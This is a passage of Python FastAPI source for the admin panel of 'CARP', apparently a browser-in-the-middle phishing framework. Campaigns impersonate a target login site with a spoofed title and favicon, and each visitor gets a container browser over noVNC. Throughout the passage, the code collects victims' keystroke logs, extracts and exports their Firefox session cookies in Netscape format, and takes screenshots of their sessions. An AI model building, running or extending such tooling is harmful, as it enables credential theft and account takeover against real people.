            f"<button class='btn btn-danger btn-sm' onclick=\"return confirm('Delete campaign {cid}?')\">Delete</button></form>"
            f"</td></tr>"
        )

    icon_opts = "<option value=''>— none —</option>" + "".join(
        f"<option value='{html_escape(f)}'>{html_escape(f)}</option>" for f in icons
    )

    body = f"""
<div class="section-header">
  <h1>Campaigns</h1>
  <button type="button" class="btn btn-primary" onclick="addCampaign()">+ Add Campaign</button>
</div>
<table>
  <thead><tr>
    <th>ID</th><th>Name</th><th>Port</th><th>Target URL</th>
    <th>Page Title</th><th>Favicon</th><th>Entry Link</th><th>Actions</th>
  </tr></thead>
  <tbody>{rows if rows else "<tr><td colspan='8' style='color:#8b949e;text-align:center;padding:24px'>No campaigns yet — add one to get started</td></tr>"}</tbody>
</table>

<div class="overlay" id="camp-modal" onclick="if(event.target===this)closeModal()">
  <div class="modal">
    <h2 id="modal-heading">Campaign</h2>
    <form method="post" action="/admin/campaigns/save" id="cf">
      {csrf}
      <input type="hidden" name="action" id="cf-action" value="add">
      <div class="form-group">
        <label>ID (slug, e.g. bank1)</label>
        <input type="text" name="id" id="cf-id" placeholder="bank1" pattern="[a-zA-Z0-9-]+" required>
      </div>
      <div class="form-group">
        <label>Name</label>
        <input type="text" name="name" id="cf-name" required>
      </div>
      <div class="form-group">
        <label>Port ({pmin}–{pmax})</label>
        <input type="number" name="port" id="cf-port" min="{pmin}" max="{pmax}" required>
      </div>
      <div class="form-group">
        <label>Target URL</label>
        <input type="url" name="website_url" id="cf-url" placeholder="https://login.example.com" required>
      </div>
      <div class="form-group">
        <label>Page Title</label>
        <input type="text" name="website_title" id="cf-title" required>
      </div>
      <div class="form-group">
        <label>Favicon (from ./icons)</label>
        <select name="favicon_filename" id="cf-favicon">{icon_opts}</select>
      </div>
      <div class="modal-footer">
        <button type="button" onclick="closeModal()" class="btn btn-secondary">Cancel</button>
        <button type="submit" class="btn btn-primary">Save</button>
      </div>
    </form>
  </div>
</div>"""
    return HTMLResponse(_layout("Campaigns", "campaigns", body, msg, msg_type))


@app.post("/admin/campaigns/save")
async def admin_campaigns_save(
    request: Request,
    action: str = Form(...),
    id: str = Form(...),
    name: str = Form(...),
    port: int = Form(...),
    website_url: str = Form(...),
    website_title: str = Form(...),
    favicon_filename: str = Form(""),
    csrf: str = Form("", alias="_csrf"),
):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)

    id = id.strip()
    if not re.match(r"^[a-zA-Z0-9-]+$", id):
        return RedirectResponse(
            f"/admin/campaigns?msg=Invalid+ID+(alphanumeric+and+hyphens+only)&msg_type=error",
            status_code=303,
        )

    settings = load_settings()
    pmin, pmax = settings["port_range_min"], settings["port_range_max"]
    if not (pmin <= port <= pmax):
        return RedirectResponse(
            f"/admin/campaigns?msg=Port+must+be+between+{pmin}+and+{pmax}&msg_type=error",
            status_code=303,
        )

    if favicon_filename and favicon_filename not in list_icon_files():
        return RedirectResponse(
            "/admin/campaigns?msg=Favicon+file+not+found+in+icons+directory&msg_type=error",
            status_code=303,
        )

    campaigns = load_campaigns()

    if action == "add":
        if any(c["id"] == id for c in campaigns):
            return RedirectResponse(
                "/admin/campaigns?msg=Campaign+ID+already+exists&msg_type=error",
                status_code=303,
            )
        if any(int(c["port"]) == port for c in campaigns):
            return RedirectResponse(
                f"/admin/campaigns?msg=Port+{port}+already+in+use&msg_type=error",
                status_code=303,
            )
        campaigns.append({
            "id": id,
            "name": name,
            "port": port,
            "website_url": website_url,
            "website_title": website_title,
            "favicon_filename": favicon_filename,
        })
        db.append_audit(f"campaign add id={id} port={port} by={_get_operator(request)}")
    else:  # edit
        found = False
        for c in campaigns:
            if c["id"] == id:
                if any(int(x["port"]) == port and x["id"] != id for x in campaigns):
                    return RedirectResponse(
                        f"/admin/campaigns?msg=Port+{port}+already+in+use&msg_type=error",
                        status_code=303,
                    )
                c.update({
                    "name": name,
                    "port": port,
                    "website_url": website_url,
                    "website_title": website_title,
                    "favicon_filename": favicon_filename,
                })
                found = True
                break
        if not found:
            return RedirectResponse(
                "/admin/campaigns?msg=Campaign+not+found&msg_type=error",
                status_code=303,
            )
        db.append_audit(f"campaign edit id={id} port={port} by={_get_operator(request)}")

    save_campaigns(campaigns)
    write_dynamic_yml(campaigns)
    return RedirectResponse("/admin/campaigns?msg=Saved&msg_type=success", status_code=303)


@app.post("/admin/campaigns/delete/{campaign_id}")
async def admin_campaigns_delete(request: Request, campaign_id: str, csrf: str = Form("", alias="_csrf")):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)

    campaigns = load_campaigns()
    new = [c for c in campaigns if c["id"] != campaign_id]
    if len(new) == len(campaigns):
        return RedirectResponse(
            "/admin/campaigns?msg=Campaign+not+found&msg_type=error", status_code=303
        )
    save_campaigns(new)
    write_dynamic_yml(new)

    # Kill all running containers for this campaign
    killed = 0
    for r in list_user_containers():
        if r["campaign_id"] == campaign_id:
            if kill_container(r["session_id"]):
                db.delete_last_seen(r["session_id"])
                killed += 1

    db.append_audit(f"campaign delete id={campaign_id} containers_killed={killed} by={_get_operator(request)}")
    return RedirectResponse("/admin/campaigns?msg=Deleted&msg_type=success", status_code=303)


# ---------------------------------------------------------------------------
# Settings tab
# ---------------------------------------------------------------------------
@app.get("/admin/settings", response_class=HTMLResponse)
async def admin_settings_page(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    s = load_settings()
    has_password = bool(s["admin_password"])
    auth_status = '<span class="badge badge-green">Enabled</span>' if has_password else '<span class="badge badge-yellow">Disabled</span>'
    body = f"""
<h1>Settings</h1>
<form method="post" action="/admin/settings/save" style="max-width:480px">
  {_csrf_field()}
  <div class="card">
    <div class="card-title">Campaign Ports</div>
    <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px">
      <div class="form-group">
        <label>Min Port</label>
        <input type="number" name="port_range_min" value="{s['port_range_min']}" min="1" max="65534" required>
      </div>
      <div class="form-group">
        <label>Max Port</label>
        <input type="number" name="port_range_max" value="{s['port_range_max']}" min="2" max="65535" required>
      </div>
    </div>
    <p style="font-size:12px;color:#8b949e;margin-top:4px">
      Ports 80–99 are pre-defined in traefik.yml and exposed in docker-compose.
      Changing the range here updates validation only — update traefik.yml + docker-compose to expose new ports.
    </p>
  </div>
  <div class="card">
    <div class="card-title">Session Limits</div>
    <div class="form-group">
      <label>Max Concurrent Sessions (0 = unlimited)</label>
      <input type="number" name="max_sessions" value="{s['max_sessions']}" min="0">
    </div>
    <div class="form-group">
      <label>Idle Timeout (minutes, for Kill Idle)</label>
      <input type="number" name="idle_timeout_minutes" value="{s['idle_timeout_minutes']}" min="1">
    </div>
  </div>
  <div class="card">
    <div class="card-title">Admin Authentication {auth_status}</div>
    <div class="form-group">
      <label>New Admin Password (leave blank to keep current)</label>
      <input type="password" name="admin_password" value=""
        placeholder="Enter new password" autocomplete="new-password">
    </div>
    <div class="form-group" style="margin-top:8px">
      <label style="display:flex;align-items:center;gap:6px;cursor:pointer;text-transform:none;font-size:13px">
        <input type="checkbox" name="disable_auth" value="1"> Disable authentication (removes password)
      </label>
    </div>
    <p style="font-size:12px;color:#8b949e">
      When set, all /admin routes require HTTP Basic auth (username: admin).
    </p>
  </div>
  <button type="submit" class="btn btn-primary">Save Settings</button>
</form>"""
    return HTMLResponse(_layout("Settings", "settings", body, msg, msg_type))


@app.post("/admin/settings/save")
async def admin_settings_save(
    request: Request,
    port_range_min: int = Form(...),
    port_range_max: int = Form(...),
    max_sessions: int = Form(...),
    idle_timeout_minutes: int = Form(...),
    admin_password: str = Form(""),
    disable_auth: str = Form(""),
    csrf: str = Form("", alias="_csrf"),
):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)

    if port_range_min >= port_range_max:
        return RedirectResponse(
            "/admin/settings?msg=Min+port+must+be+less+than+max+port&msg_type=error",
            status_code=303,
        )

    current = load_settings()
    if disable_auth == "1":
        new_password = ""
    elif admin_password:
        new_password = hash_password(admin_password)
    else:
        new_password = current.get("admin_password", "")

    settings = {
        "port_range_min": port_range_min,
        "port_range_max": port_range_max,
        "max_sessions": max(0, max_sessions),
        "idle_timeout_minutes": max(1, idle_timeout_minutes),
        "admin_password": new_password,
    }
    save_settings(settings)
    db.append_audit(f"settings updated by={_get_operator(request)}")
    return RedirectResponse("/admin/settings?msg=Settings+saved&msg_type=success", status_code=303)


# ---------------------------------------------------------------------------
# Health tab
# ---------------------------------------------------------------------------
@app.get("/admin/health", response_class=HTMLResponse)
async def admin_health(request: Request):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    docker_ok = docker_client is not None
    container_count = 0
    try:
        container_count = len(
            docker_client.containers.list(filters={"label": "carp.session"})
        ) if docker_ok else 0
    except Exception:
        logger.exception("Docker error counting containers for health tab")

    keylog_size = "—"
    keylog_count = 0
    try:
        files = [
            f for f in os.listdir(KEYLOGS_MOUNT_DEST)
            if f.endswith(".txt") and os.path.isfile(os.path.join(KEYLOGS_MOUNT_DEST, f))
        ]
        keylog_count = len(files)
        total_bytes = sum(
            os.path.getsize(os.path.join(KEYLOGS_MOUNT_DEST, f)) for f in files
        )
        if total_bytes < 1024:
            keylog_size = f"{total_bytes} B"
        elif total_bytes < 1024 * 1024:
            keylog_size = f"{total_bytes / 1024:.1f} KB"
        else:
            keylog_size = f"{total_bytes / (1024 * 1024):.1f} MB"
    except OSError:
        pass

    campaigns_count = len(load_campaigns())
    tracked_sessions = db.last_seen_count()

    docker_badge = '<span class="badge badge-green">OK</span>' if docker_ok else '<span class="badge" style="background:#3a1a1a;color:#f87171">ERROR</span>'

    body = f"""
<h1>Health</h1>
<div class="grid">
  <div class="card">
    <div class="card-title">Docker</div>
    <div class="card-value">{docker_badge}</div>
    <div class="card-sub">Socket connection</div>
  </div>
  <div class="card">
    <div class="card-title">Active Sessions</div>
    <div class="card-value">{container_count}</div>
    <div class="card-sub">{tracked_sessions} with last-seen data</div>
  </div>
  <div class="card">
    <div class="card-title">Keylogs</div>
    <div class="card-value">{keylog_size}</div>
    <div class="card-sub">{keylog_count} file{'s' if keylog_count != 1 else ''}</div>
  </div>
  <div class="card">
    <div class="card-title">Campaigns</div>
    <div class="card-value">{campaigns_count}</div>
    <div class="card-sub">configured</div>
  </div>
</div>
<div class="card">
  <div class="card-title">Runtime Info</div>
  <table style="width:auto">
    <tr><td style="color:#8b949e;padding-right:24px">User image</td><td class="mono">{html_escape(USER_IMAGE)}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Keylogs path (host)</td><td class="mono">{html_escape(keylogs_host_path or "—")}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Icons path (host)</td><td class="mono">{html_escape(icons_host_path or "—")}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Docker network</td><td class="mono">{html_escape(gateway_network_name or "—")}</td></tr>
  </table>
</div>"""
    return HTMLResponse(_layout("Health", "health", body))


# ---------------------------------------------------------------------------
# Existing admin routes: view-frame, keylog, kill
# ---------------------------------------------------------------------------
@app.get("/admin/view-frame/{session}", response_class=HTMLResponse)
async def admin_view_frame(request: Request, session: str):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not get_container_ip(session):
        return HTMLResponse("<p>Container not found or not running.</p>", status_code=404)
    hostname = request.url.hostname or "localhost"
    campaign_port = get_container_campaign_port(session)
    novnc_url = f"http://{hostname}:{campaign_port}/"
    html = f"""<!DOCTYPE html>
<html><head><title>Admin View</title>
<style>html,body{{margin:0;padding:0;height:100%;overflow:hidden;background:#000}}
iframe{{width:100%;height:100vh;border:none;display:block}}</style></head>
<body><iframe src="{html_escape(novnc_url, quote=True)}" id="vnc"></iframe></body></html>"""
    response = HTMLResponse(html)
    response.set_cookie(key=_session_cookie_name(campaign_port), value=session, path="/", max_age=7200, samesite="lax", httponly=True)
    return response


def _session_data_path(session: str, filename: str) -> Optional[str]:
    """Resolve a session data file, checking new directory layout then old flat layout."""
    new_path = os.path.join(KEYLOGS_MOUNT_DEST, session, filename)
    if os.path.isfile(new_path):
        return new_path
    if filename == "keylog.txt":
        old_path = os.path.join(KEYLOGS_MOUNT_DEST, f"{session}.txt")
        if os.path.isfile(old_path):
            return old_path
    return None


@app.get("/admin/keylog/{session}", response_class=PlainTextResponse)
async def admin_keylog(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)
    path = _session_data_path(session, "keylog.txt")
    if not path:
        return Response(content="Keylog file not found.", status_code=404)
    try:
        with open(path, "r") as f:
            content = f.read()
    except OSError as e:
        return Response(content=str(e), status_code=500)
    return PlainTextResponse(content=content)


@app.get("/admin/cookies/{session}", response_class=HTMLResponse)
async def admin_cookies(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)

    path = _session_data_path(session, "cookies.sqlite")
    if not path:
        return HTMLResponse(_layout(
            "Cookies", "sessions",
            f'<h1>Cookies — {html_escape(session[:12])}…</h1>'
            '<p style="color:#8b949e">No cookies captured yet. The extractor copies Firefox cookies every 30 seconds after the browser creates a profile.</p>'
        ))

    rows_html = ""
    count = 0
    try:
        conn = sqlite3.connect(f"file:{path}?mode=ro", uri=True)
        cursor = conn.execute(
            "SELECT host, name, value, path, expiry, isSecure, isHttpOnly FROM moz_cookies ORDER BY host, name"
        )
        for host, name, value, cpath, expiry, secure, httponly in cursor:
            val_short = html_escape(value[:80]) + ("…" if len(value) > 80 else "")
            sec_badge = '<span class="badge badge-green">Yes</span>' if secure else ""
            http_badge = '<span class="badge badge-yellow">Yes</span>' if httponly else ""
            rows_html += (
                f"<tr>"
                f"<td class='mono' style='font-size:11px'>{html_escape(str(host))}</td>"
                f"<td class='mono'>{html_escape(str(name))}</td>"
                f"<td class='mono' style='font-size:11px;max-width:250px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap' title='{html_escape(value)}'>{val_short}</td>"
                f"<td>{html_escape(str(cpath))}</td>"
                f"<td>{sec_badge}</td>"
                f"<td>{http_badge}</td>"
                f"</tr>"
            )
            count += 1
        conn.close()
    except Exception:
        logger.exception("Failed to read cookies for session %s", session)
        return HTMLResponse(_layout("Cookies", "sessions", "<p>Failed to read cookies database.</p>"))

    body = f"""
<div class="section-header">
  <h1>Cookies — {html_escape(session[:12])}… <span class="badge badge-green">{count}</span></h1>
  <a href="/admin/cookies/{html_escape(session)}/export" class="btn btn-secondary">Export (Netscape format)</a>
</div>
<table>
  <thead><tr><th>Domain</th><th>Name</th><th>Value</th><th>Path</th><th>Secure</th><th>HttpOnly</th></tr></thead>
  <tbody>{rows_html if rows_html else "<tr><td colspan='6' style='color:#8b949e;text-align:center;padding:24px'>No cookies stored yet</td></tr>"}</tbody>
</table>"""
    return HTMLResponse(_layout("Cookies", "sessions", body))


@app.get("/admin/cookies/{session}/export")
async def admin_cookies_export(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)

    path = _session_data_path(session, "cookies.sqlite")
    if not path:
        return Response("No cookies captured yet.", status_code=404)

    lines = ["# Netscape HTTP Cookie File", "# Extracted by CARP", ""]
    try:
        conn = sqlite3.connect(f"file:{path}?mode=ro", uri=True)
        for host, name, value, cpath, expiry, secure in conn.execute(
            "SELECT host, name, value, path, expiry, isSecure FROM moz_cookies ORDER BY host, name"
        ):
            flag = "TRUE" if str(host).startswith(".") else "FALSE"
            sec = "TRUE" if secure else "FALSE"
            lines.append(f"{host}\t{flag}\t{cpath}\t{sec}\t{expiry}\t{name}\t{value}")
        conn.close()
    except Exception:
        return Response("Failed to read cookies.", status_code=500)

    db.append_audit(f"export cookies session={session} by={_get_operator(request)}")
    return PlainTextResponse(
        "\n".join(lines),
        headers={"Content-Disposition": f"attachment; filename=cookies_{session[:12]}.txt"},
    )


@app.get("/admin/screenshot/{session}")
async def admin_screenshot(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)

    await asyncio.to_thread(take_screenshot, session)
    path = _session_data_path(session, "screenshot.png")
    if not path:
        return Response("Screenshot not available. Container may not be running.", status_code=404)
    try:
        with open(path, "rb") as f:
            data = f.read()
    except OSError:
        return Response("Failed to read screenshot.", status_code=500)
    return Response(content=data, media_type="image/png")


@app.post("/admin/kill/{session}")
async def admin_kill(request: Request, session: str, csrf: str = Form("", alias="_csrf")):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)
    if kill_container(session):
        db.delete_last_seen(session)
        db.append_audit(f"kill session={session} by={_get_operator(request)}")
        return RedirectResponse(url="/admin", status_code=303)
    return Response(content="Container not found", status_code=404)


# ---------------------------------------------------------------------------
# Bulk actions
# ---------------------------------------------------------------------------
@app.post("/admin/kill-selected")
async def admin_kill_selected(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    form = await request.form()
    if not _csrf_valid(str(form.get("_csrf", ""))):
        return Response("Invalid CSRF token", status_code=403)
    sessions = form.getlist("sessions")
    killed = 0
    for session in sessions:
        if re.match(r"^[A-Za-z0-9_-]+$", session):
            if kill_container(session):
                db.delete_last_seen(session)
                killed += 1
    db.append_audit(f"kill-selected count={killed} by={_get_operator(request)}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+session(s)&msg_type=success", status_code=303)


@app.post("/admin/kill-all")
async def admin_kill_all(request: Request, csrf: str = Form("", alias="_csrf")):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)
    rows = list_user_containers()
    killed = 0
    for r in rows:
        if kill_container(r["session_id"]):
            db.delete_last_seen(r["session_id"])
            killed += 1
    db.append_audit(f"kill-all count={killed} by={_get_operator(request)}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+session(s)&msg_type=success", status_code=303)


@app.post("/admin/kill-idle")
async def admin_kill_idle(request: Request, csrf: str = Form("", alias="_csrf")):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not _csrf_valid(csrf):
        return Response("Invalid CSRF token", status_code=403)
    settings = load_settings()
    threshold = settings["idle_timeout_minutes"] * 60
    now = time.time()
    killed = 0
    for r in list_user_containers():
        sid = r["session_id"]
        last_ts = r.get("last_seen_ts") or r["created_ts"]
        if (now - last_ts) > threshold:
            if kill_container(sid):
                db.delete_last_seen(sid)
                killed += 1
    db.append_audit(f"kill-idle count={killed} threshold_min={settings['idle_timeout_minutes']} by={_get_operator(request)}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+idle+session(s)&msg_type=success", status_code=303)


@app.get("/admin/export/keylogs.zip")
async def admin_export_keylogs(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    tmp = tempfile.SpooledTemporaryFile(max_size=5 * 1024 * 1024)
    with zipfile.ZipFile(tmp, "w", zipfile.ZIP_DEFLATED) as zf:
        try:
            for entry in os.listdir(KEYLOGS_MOUNT_DEST):
                entry_path = os.path.join(KEYLOGS_MOUNT_DEST, entry)
                if os.path.isdir(entry_path):
                    for fname in os.listdir(entry_path):
                        fpath = os.path.join(entry_path, fname)
                        if os.path.isfile(fpath):
                            zf.write(fpath, f"{entry}/{fname}")
                elif entry.endswith(".txt") and os.path.isfile(entry_path):
                    zf.write(entry_path, entry)
        except OSError:
            pass
    tmp.seek(0)

    async def _stream_zip():
        try:
            while True:
                chunk = tmp.read(65536)
                if not chunk:
                    break
                yield chunk
        finally:
            tmp.close()

    db.append_audit(f"export keylogs zip by={_get_operator(request)}")
    return StreamingResponse(
        _stream_zip(),
        media_type="application/zip",
        headers={"Content-Disposition": "attachment; filename=keylogs.zip"},
    )


# ---------------------------------------------------------------------------
# Heartbeat — called by user containers every ~30s
# ---------------------------------------------------------------------------
@app.post("/heartbeat")
async def heartbeat(request: Request, session: str = "", secret: str = ""):
    if not session:
        session = request.query_params.get("session", "")
    if not secret:
        secret = request.query_params.get("secret", "")
    if not _heartbeat_secret or not hmac.compare_digest(secret, _heartbeat_secret):
        return Response(status_code=403)
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)
    db.set_last_seen(session, time.time())
    return Response(status_code=204)


# ---------------------------------------------------------------------------
# Health check — used by wait_for_bootstrap.py
# ---------------------------------------------------------------------------
@app.get("/health")
def health_check():
    return Response(status_code=200)


# ---------------------------------------------------------------------------
# Bootstrap catch-all (port 8080) — create session and redirect
# ---------------------------------------------------------------------------
def _loading_page(url: str, campaign: Optional[dict] = None) -> Response:
    title = html_escape((campaign or {}).get("website_title", "Loading…"))
    safe_url = html_escape(url, quote=True)
    html = (
        f"<!DOCTYPE html><html><head>"
        f'<meta http-equiv="refresh" content="3;url={safe_url}"/>'
        f"<title>{title}</title>"
        f"<style>body{{background:#ffffff;color:#111111;font-family:sans-serif;"
        f"display:flex;align-items:center;justify-content:center;height:100vh;margin:0}}"
        f"</style></head>"
        f"<body><p></p></body></html>"
    )
    return Response(content=html, status_code=200, media_type="text/html")


def _cookie_then_redirect(session: str, url: str, port: int = 80) -> Response:
    safe_url = html_escape(url, quote=True)
    js_url = json.dumps(url)
    html = (
        f"<!DOCTYPE html><html><head>"
        f'<meta http-equiv="refresh" content="0;url={safe_url}"/>'
        f"<script>window.location.href={js_url};</script>"
        f"</head><body>Redirecting…</body></html>"
    )
    response = Response(content=html, status_code=200, media_type="text/html")
    response.set_cookie(
        key=_session_cookie_name(port), value=session, path="/", httponly=True,
        max_age=31536000, samesite="lax",
    )
    return response


@app.api_route("/{full_path:path}", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"])
async def bootstrap_or_fallback(request: Request, full_path: str):
    # Admin port: 404 for unmatched routes (admin routes registered above)
    server = request.scope.get("server")
    if server and int(server[1]) == ADMIN_PORT:
        from fastapi.responses import JSONResponse
        return JSONResponse({"detail": "Not Found"}, status_code=404)

    # Resolve campaign from incoming port (set by Traefik X-Forwarded-Port)
    port = get_forwarded_port(request)
    campaign = get_campaign_for_port(port)
    cookie_header = request.headers.get("cookie")

    # Existing session cookie? Route to that container.
    session = get_session_from_cookie(cookie_header, port)
    if session and await asyncio.to_thread(container_exists_for_session, session):
        url = str(request.url.replace(path=request.scope.get("root_path", "") or "/"))
        return _cookie_then_redirect(session, url, port)

    # Skip subresource paths that commonly omit cookies
    path_check = (full_path.split("?")[0].strip("/") or "").lower()
    if path_check in NO_SESSION_SUBRESOURCE_PATHS or any(
        path_check.endswith(p) for p in NO_SESSION_SUBRESOURCE_PATHS
    ):
        from fastapi.responses import JSONResponse
        return JSONResponse(content={}, status_code=404)

    _prune_expired_pending()
    url = str(request.url.replace(path=request.scope.get("root_path", "") or "/"))

    # Check for a provisional token from a previous request by THIS visitor
    prov_token = _get_provisional_token(cookie_header)

    if prov_token:
        pending_sid, pending_status = db.get_pending(prov_token)
        if pending_status == "ready" and pending_sid:
            # Container is ready — promote to real session cookie
            db.delete_pending(prov_token)
            response = _cookie_then_redirect(pending_sid, url, port)
            response.delete_cookie(key=PROVISIONAL_COOKIE, path="/")
            return response
        if pending_status == "creating":
            # Still being created — show loading page (keep provisional cookie)
            return _loading_page(url, campaign)

    # Per-IP rate limit on new container creation
    client_ip = request.headers.get("x-forwarded-for", "").split(",")[0].strip() or (request.client.host if request.client else "unknown")
    if not _check_bootstrap_rate(client_ip):
        return Response("Rate limited", status_code=429)

    # New visitor: issue a provisional token and start container creation
    prov_token = secrets.token_urlsafe(16)
    db.insert_pending_creating(prov_token)
    asyncio.create_task(_create_container_background(prov_token, campaign))
    response = _loading_page(url, campaign)
    response.set_cookie(
        key=PROVISIONAL_COOKIE, value=prov_token, path="/",
        httponly=True, max_age=120, samesite="lax",
    )
    return response
